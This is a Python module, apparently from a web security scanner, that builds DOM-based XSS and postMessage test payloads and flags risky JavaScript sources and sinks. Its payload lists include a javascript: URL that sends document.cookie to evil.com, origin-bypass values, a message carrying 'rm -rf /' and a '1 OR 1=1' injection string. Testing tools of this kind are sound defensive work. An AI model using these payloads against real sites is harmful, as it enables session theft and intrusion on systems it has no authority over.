"""DOM-based XSS and postMessage Testing module."""

from __future__ import annotations

from dataclasses import dataclass
from typing import Any
from enum import Enum
import re
import json
import urllib.parse


class DOMXSSVector(str, Enum):
    """Types of DOM-based XSS vectors."""
    LOCATION_HREF = "location_href"
    LOCATION_HASH = "location_hash"
    LOCATION_SEARCH = "location_search"
    DOCUMENT_URL = "document_url"
    DOCUMENT_REFERRER = "document_referrer"
    DOCUMENT_WRITE = "document_write"
    DOCUMENT_WRITELN = "document_writeln"
    INNER_HTML = "inner_html"
    OUTER_HTML = "outer_html"
    INSERT_ADJACENT_HTML = "insert_adjacent_html"
    JQUERY_HTML = "jquery_html"
    JQUERY_APPEND = "jquery_append"
    EVAL = "eval"
    SET_TIMEOUT = "set_timeout"
    SET_INTERVAL = "set_interval"
    FUNCTION_CONSTRUCTOR = "function_constructor"
    POST_MESSAGE = "post_message"
    MESSAGE_EVENT = "message_event"
    STORAGE_EVENT = "storage_event"
    HASH_CHANGE = "hash_change"
    POPSTATE = "popstate"
    BEFOREUNLOAD = "beforeunload"
    WEB_SOCKET = "web_socket"
    WORKER = "worker"
    IFRAME = "iframe"
    OBJECT_URL = "object_url"
    TEMPLATE = "template"


class PostMessageVector(str, Enum):
    """Types of postMessage attack vectors."""
    ORIGIN_VALIDATION = "origin_validation"
    MESSAGE_TAMPERING = "message_tampering"
    SENSITIVE_DATA_LEAK = "sensitive_data_leak"
    XSS_VIA_POSTMESSAGE = "xss_via_postmessage"
    CSRF_VIA_POSTMESSAGE = "csrf_via_postmessage"
    CLICKJACKING = "clickjacking"
    IFRAME_COMMUNICATION = "iframe_communication"
    WINDOW_OPEN = "window_open"
    BROADCAST_CHANNEL = "broadcast_channel"


@dataclass
class DOMXSSPayload:
    """A DOM-based XSS test payload."""
    name: str
    vector: DOMXSSVector
    sink: str
    source: str
    payload: str
    description: str
    context: str = "html"


@dataclass
class PostMessagePayload:
    """A postMessage test payload."""
    name: str
    vector: PostMessageVector
    message: dict[str, Any]
    target_origin: str
    description: str


@dataclass
class DOMSink:
    """A DOM sink that can lead to XSS."""
    name: str
    vector: DOMXSSVector
    element: str | None
    property: str
    method: str | None
    description: str


@dataclass
class DOMSource:
    """A DOM source that can be controlled by attacker."""
    name: str
    vector: DOMXSSVector
    property: str
    description: str


# Common DOM XSS sinks
DOM_SINKS = [
    DOMSink("location.href", DOMXSSVector.LOCATION_HREF, None, "href", None, "Navigation via location.href"),
    DOMSink("location.hash", DOMXSSVector.LOCATION_HASH, None, "hash", None, "Hash fragment manipulation"),
    DOMSink("location.search", DOMXSSVector.LOCATION_SEARCH, None, "search", None, "Query string manipulation"),
    DOMSink("document.write", DOMXSSVector.DOCUMENT_WRITE, None, None, "write", "Direct document write"),
    DOMSink("document.writeln", DOMXSSVector.DOCUMENT_WRITELN, None, None, "writeln", "Direct document write with newline"),
    DOMSink("innerHTML", DOMXSSVector.INNER_HTML, "Element", "innerHTML", None, "HTML content injection"),
    DOMSink("outerHTML", DOMXSSVector.OUTER_HTML, "Element", "outerHTML", None, "Outer HTML injection"),
    DOMSink("insertAdjacentHTML", DOMXSSVector.INSERT_ADJACENT_HTML, "Element", None, "insertAdjacentHTML", "Adjacent HTML injection"),
    DOMSink("jQuery.html()", DOMXSSVector.JQUERY_HTML, "jQuery", None, "html", "jQuery HTML setter"),
    DOMSink("jQuery.append()", DOMXSSVector.JQUERY_APPEND, "jQuery", None, "append", "jQuery append"),
    DOMSink("eval()", DOMXSSVector.EVAL, None, None, "eval", "Code evaluation"),
    DOMSink("setTimeout()", DOMXSSVector.SET_TIMEOUT, None, None, "setTimeout", "Timer-based code execution"),
    DOMSink("setInterval()", DOMXSSVector.SET_INTERVAL, None, None, "setInterval", "Interval-based code execution"),
    DOMSink("Function()", DOMXSSVector.FUNCTION_CONSTRUCTOR, None, None, "Function", "Function constructor"),
    DOMSink("postMessage()", DOMXSSVector.POST_MESSAGE, "Window", None, "postMessage", "Cross-origin messaging"),
]

# Common DOM XSS sources
DOM_SOURCES = [
    DOMSource("location.href", DOMXSSVector.LOCATION_HREF, "href", "Full URL"),
    DOMSource("location.hash", DOMXSSVector.LOCATION_HASH, "hash", "Hash fragment"),
    DOMSource("location.search", DOMXSSVector.LOCATION_SEARCH, "search", "Query string"),
    DOMSource("document.URL", DOMXSSVector.DOCUMENT_URL, "URL", "Document URL"),
    DOMSource("document.referrer", DOMXSSVector.DOCUMENT_REFERRER, "referrer", "Referrer header"),
    DOMSource("window.name", DOMXSSVector.LOCATION_HREF, "name", "Window name"),
    DOMSource("localStorage", DOMXSSVector.STORAGE_EVENT, "localStorage", "Local storage"),
    DOMSource("sessionStorage", DOMXSSVector.STORAGE_EVENT, "sessionStorage", "Session storage"),
    DOMSource("postMessage data", DOMXSSVector.POST_MESSAGE, "event.data", "postMessage data"),
    DOMSource("message event", DOMXSSVector.MESSAGE_EVENT, "event", "MessageEvent"),
    DOMSource("hashchange", DOMXSSVector.HASH_CHANGE, "location.hash", "Hash change event"),
    DOMSource("popstate", DOMXSSVector.POPSTATE, "history.state", "Popstate event"),
]


def generate_dom_xss_payloads() -> list[DOMXSSPayload]:
    """Generate DOM-based XSS test payloads."""
    payloads = []

    # Basic XSS payloads for different contexts
    html_payloads = [
        '<img src=x onerror=alert(1)>',
        '<svg onload=alert(1)>',
        '<body onload=alert(1)>',
        '<input onfocus=alert(1) autofocus>',
        '<select onfocus=alert(1) autofocus>',
        '<textarea onfocus=alert(1) autofocus>',
        '<keygen onfocus=alert(1) autofocus>',
        '<video onloadstart=alert(1)>',
        '<audio onloadstart=alert(1)>',
        '<details open ontoggle=alert(1)>',
        '<marquee onstart=alert(1)>',
        '<form onsubmit=alert(1)><input type=submit>',
        '<isindex onsubmit=alert(1)>',
    ]

    # JavaScript execution payloads
    js_payloads = [
        'javascript:alert(1)',
        'javascript:eval(atob("YWxlcnQoMSk="))',
        'javascript:fetch("https://evil.com?c="+document.cookie)',
        'data:text/html,<script>alert(1)</script>',
        'vbscript:msgbox(1)',
    ]

    # Event handler payloads
    event_payloads = [
        'onload=alert(1)',
        'onerror=alert(1)',
        'onmouseover=alert(1)',
        'onfocus=alert(1)',
        'onanimationstart=alert(1)',
        'ontransitionend=alert(1)',
    ]

    # Template literal payloads
    template_payloads = [
        '${alert(1)}',
        '#{alert(1)}',
        '{{alert(1)}}',
        '<%= alert(1) %>',
        '<% alert(1) %>',
    ]

    # Generate payloads for each sink
    for sink in DOM_SINKS:
        if sink.vector in (DOMXSSVector.INNER_HTML, DOMXSSVector.OUTER_HTML,
                          DOMXSSVector.INSERT_ADJACENT_HTML, DOMXSSVector.JQUERY_HTML,
                          DOMXSSVector.JQUERY_APPEND, DOMXSSVector.DOCUMENT_WRITE,
                          DOMXSSVector.DOCUMENT_WRITELN):
            for hp in html_payloads[:5]:
                payloads.append(DOMXSSPayload(
                    name=f"{sink.name.replace('.', '_').replace('()', '')}_{hashlib.md5(hp.encode()).hexdigest()[:6]}",
                    vector=sink.vector,
                    sink=sink.name,
                    source="user_input",
                    payload=hp,
                    description=f"HTML injection via {sink.name}",
                    context="html",
                ))

        if sink.vector in (DOMXSSVector.LOCATION_HREF, DOMXSSVector.LOCATION_HASH,
                          DOMXSSVector.LOCATION_SEARCH):
            for jp in js_payloads:
                payloads.append(DOMXSSPayload(
                    name=f"{sink.name.replace('.', '_')}_{hashlib.md5(jp.encode()).hexdigest()[:6]}",
                    vector=sink.vector,
                    sink=sink.name,
                    source="user_input",
                    payload=jp,
                    description=f"JavaScript URL via {sink.name}",
                    context="url",
                ))

        if sink.vector in (DOMXSSVector.EVAL, DOMXSSVector.SET_TIMEOUT,
                          DOMXSSVector.SET_INTERVAL, DOMXSSVector.FUNCTION_CONSTRUCTOR):
            for jp in ['alert(1)', 'eval("alert(1)")', 'Function("alert(1)")()']:
                payloads.append(DOMXSSPayload(
                    name=f"{sink.name.replace('.', '_').replace('()', '')}_{hashlib.md5(jp.encode()).hexdigest()[:6]}",
                    vector=sink.vector,
                    sink=sink.name,
                    source="user_input",
                    payload=jp,
                    description=f"Code execution via {sink.name}",
                    context="javascript",
                ))

    # PostMessage specific payloads
    pm_payloads = [
        '{"type":"xss","data":"<img src=x onerror=alert(1)>"}',
        '{"action":"eval","code":"alert(1)"}',
        '{"cmd":"redirect","url":"javascript:alert(1)"}',
        '{"template":"{{7*7}}"}',
        '{"html":"<svg onload=alert(1)>"}',
    ]
    for pp in pm_payloads:
        payloads.append(DOMXSSPayload(
            name=f"postmessage_{hashlib.md5(pp.encode()).hexdigest()[:8]}",
            vector=DOMXSSVector.POST_MESSAGE,
            sink="postMessage",
            source="message_event",
            payload=pp,
            description=f"postMessage XSS: {pp[:50]}",
            context="json",
        ))

    return payloads


def generate_postmessage_payloads() -> list[PostMessagePayload]:
    """Generate postMessage test payloads."""
    payloads = []

    # Origin validation bypass
    origin_tests = [
        "*",
        "https://evil.com",
        "https://target.evil.com",
        "null",
        "file://",
        "",
    ]
    for ot in origin_tests:
        payloads.append(PostMessagePayload(
            name=f"origin_{ot.replace(':', '_').replace('/', '_').replace('.', '_')[:30] or 'empty'}",
            vector=PostMessageVector.ORIGIN_VALIDATION,
            message={"type": "test", "data": "probe"},
            target_origin=ot,
            description=f"postMessage origin validation: {ot or 'empty'}",
        ))

    # Message tampering
    tamper_tests = [
        {"type": "auth", "token": "stolen_token"},
        {"type": "redirect", "url": "https://evil.com"},
        {"type": "eval", "code": "alert(1)"},
        {"type": "storage", "key": "session", "value": "hacked"},
        {"type": "click", "target": "admin_button"},
        {"action": "delete", "id": "1 OR 1=1"},
        {"command": "exec", "args": ["rm", "-rf", "/"]},
    ]
    for tt in tamper_tests:
        payloads.append(PostMessagePayload(
            name=f"tamper_{tt.get('type', tt.get('action', tt.get('command', 'unknown')))}",
            vector=PostMessageVector.MESSAGE_TAMPERING,
            message=tt,
            target_origin="*",
            description=f"Message tampering: {tt}",
        ))

    # Sensitive data leak
    sensitive_tests = [
        {"type": "get_token"},
        {"type": "get_user"},
        {"type": "get_config"},
        {"type": "get_storage"},
        {"type": "get_cookies"},
        {"action": "export", "data": "all"},
    ]
    for st in sensitive_tests:
        payloads.append(PostMessagePayload(
            name=f"leak_{st.get('type', st.get('action', 'unknown'))}",
            vector=PostMessageVector.SENSITIVE_DATA_LEAK,
            message=st,
            target_origin="*",
            description=f"Sensitive data leak: {st}",
        ))

    # XSS via postMessage
    xss_tests = [
        {"type": "render", "html": "<img src=x onerror=alert(1)>"},
        {"type": "template", "content": "{{alert(1)})"},
        {"action": "update_dom", "selector": "#app", "content": "<svg onload=alert(1)>"},
        {"command": "execute", "script": "alert(1)"},
    ]
    for xt in xss_tests:
        payloads.append(PostMessagePayload(
            name=f"xss_{xt.get('type', xt.get('action', xt.get('command', 'unknown')))}",
            vector=PostMessageVector.XSS_VIA_POSTMESSAGE,
            message=xt,
            target_origin="*",
            description=f"XSS via postMessage: {xt}",
        ))

    # Clickjacking via postMessage
    payloads.append(PostMessagePayload(
        name="clickjacking_frame",
        vector=PostMessageVector.CLICKJACKING,
        message={"type": "frame_ready", "action": "click", "target": "confirm_delete"},
        target_origin="*",
        description="Clickjacking via postMessage",
    ))

    return payloads


def detect_dom_xss_patterns(js_code: str) -> list[dict]:
    """Detect potential DOM XSS patterns in JavaScript code."""
    findings = []

    # Patterns for sources
    source_patterns = [
        (r'location\.href', 'location.href', DOMXSSVector.LOCATION_HREF),
        (r'location\.hash', 'location.hash', DOMXSSVector.LOCATION_HASH),
        (r'location\.search', 'location.search', DOMXSSVector.LOCATION_SEARCH),
        (r'document\.URL', 'document.URL', DOMXSSVector.DOCUMENT_URL),
        (r'document\.referrer', 'document.referrer', DOMXSSVector.DOCUMENT_REFERRER),
        (r'window\.name', 'window.name', DOMXSSVector.LOCATION_HREF),
        (r'localStorage', 'localStorage', DOMXSSVector.STORAGE_EVENT),
        (r'sessionStorage', 'sessionStorage', DOMXSSVector.STORAGE_EVENT),
        (r'postMessage\s*\(', 'postMessage', DOMXSSVector.POST_MESSAGE),
        (r'addEventListener\s*\(\s*[\'"]message[\'"]', 'message event', DOMXSSVector.MESSAGE_EVENT),
        (r'addEventListener\s*\(\s*[\'"]hashchange[\'"]', 'hashchange', DOMXSSVector.HASH_CHANGE),
        (r'addEventListener\s*\(\s*[\'"]popstate[\'"]', 'popstate', DOMXSSVector.POPSTATE),
    ]

    # Patterns for sinks
    sink_patterns = [
        (r'\.innerHTML\s*=', 'innerHTML', DOMXSSVector.INNER_HTML),
        (r'\.outerHTML\s*=', 'outerHTML', DOMXSSVector.OUTER_HTML),
        (r'\.insertAdjacentHTML\s*\(', 'insertAdjacentHTML', DOMXSSVector.INSERT_ADJACENT_HTML),
        (r'\.write\s*\(', 'document.write', DOMXSSVector.DOCUMENT_WRITE),
        (r'\.writeln\s*\(', 'document.writeln', DOMXSSVector.DOCUMENT_WRITELN),
        (r'\.html\s*\(', 'jQuery.html()', DOMXSSVector.JQUERY_HTML),
        (r'\.append\s*\(', 'jQuery.append()', DOMXSSVector.JQUERY_APPEND),
        (r'eval\s*\(', 'eval()', DOMXSSVector.EVAL),
        (r'setTimeout\s*\(', 'setTimeout()', DOMXSSVector.SET_TIMEOUT),
        (r'setInterval\s*\(', 'setInterval()', DOMXSSVector.SET_INTERVAL),
        (r'new\s+Function\s*\(', 'Function()', DOMXSSVector.FUNCTION_CONSTRUCTOR),
        (r'postMessage\s*\(', 'postMessage()', DOMXSSVector.POST_MESSAGE),
        (r'location\.href\s*=', 'location.href', DOMXSSVector.LOCATION_HREF),
        (r'location\.hash\s*=', 'location.hash', DOMXSSVector.LOCATION_HASH),
        (r'location\.search\s*=', 'location.search', DOMXSSVector.LOCATION_SEARCH),
    ]

    lines = js_code.split('\n')
    for i, line in enumerate(lines):
        # Check sources
        for pattern, name, vector in source_patterns:
            if re.search(pattern, line, re.IGNORECASE):
                findings.append({
                    'type': 'source',
                    'name': name,
                    'vector': vector.value,
                    'line': i + 1,
                    'code': line.strip()[:100],
                })

        # Check sinks
        for pattern, name, vector in sink_patterns:
            if re.search(pattern, line, re.IGNORECASE):
                findings.append({
                    'type': 'sink',
                    'name': name,
                    'vector': vector.value,
                    'line': i + 1,
                    'code': line.strip()[:100],
                })

    return findings


def detect_postmessage_patterns(js_code: str) -> list[dict]:
    """Detect postMessage related patterns in JavaScript code."""
    findings = []

    patterns = [
        (r'addEventListener\s*\(\s*[\'"]message[\'"]', 'message listener', PostMessageVector.MESSAGE_EVENT),
        (r'postMessage\s*\(', 'postMessage call', PostMessageVector.ORIGIN_VALIDATION),
        (r'event\.origin', 'origin check', PostMessageVector.ORIGIN_VALIDATION),
        (r'event\.source', 'source check', PostMessageVector.ORIGIN_VALIDATION),
        (r'event\.data', 'data access', PostMessageVector.MESSAGE_TAMPERING),
        (r'window\.open\s*\(', 'window.open', PostMessageVector.WINDOW_OPEN),
        (r'iframe', 'iframe', PostMessageVector.IFRAME_COMMUNICATION),
        (r'new\s+BroadcastChannel\s*\(', 'BroadcastChannel', PostMessageVector.BROADCAST_CHANNEL),
        (r'\.contentWindow', 'iframe contentWindow', PostMessageVector.IFRAME_COMMUNICATION),
        (r'\.contentDocument', 'iframe contentDocument', PostMessageVector.IFRAME_COMMUNICATION),
    ]

    lines = js_code.split('\n')
    for i, line in enumerate(lines):
        for pattern, name, vector in patterns:
            if re.search(pattern, line, re.IGNORECASE):
                findings.append({
                    'type': 'postmessage',
                    'name': name,
                    'vector': vector.value,
                    'line': i + 1,
                    'code': line.strip()[:100],
                })

    return findings


def analyze_dom_xss_flow(source: str, sink: str, code_between: str) -> dict:
    """Analyze if there's a path from source to sink."""
    # Simplified analysis - check if source value flows to sink
    # without proper sanitization

    sanitization_patterns = [
        r'encodeURI',
        r'encodeURIComponent',
        r'escape\s*\(',
        r'DOMPurify',
        r'sanitize',
        r'xss\s*filter',
        r'html\s*escape',
        r'textContent',
        r'innerText',
    ]

    has_sanitization = any(re.search(p, code_between, re.IGNORECASE) for p in sanitization_patterns)

    return {
        'source': source,
        'sink': sink,
        'vulnerable': not has_sanitization,
        'sanitization_detected': has_sanitization,
        'code_sample': code_between[:200],
    }


# Common postMessage endpoints to test
POSTMESSAGE_ENDPOINTS = [
    "/embed",
    "/widget",
    "/iframe",
    "/chat",
    "/comments",
    "/player",
    "/video",
    "/map",
    "/payment",
    "/auth",
    "/login",
    "/oauth",
    "/sso",
    "/api/widget",
    "/api/embed",
]

# Common message event handlers to look for
MESSAGE_HANDLERS = [
    "onmessage",
    "addEventListener('message'",
    'addEventListener("message"',
    "addEventListener(`message`",
]


import hashlib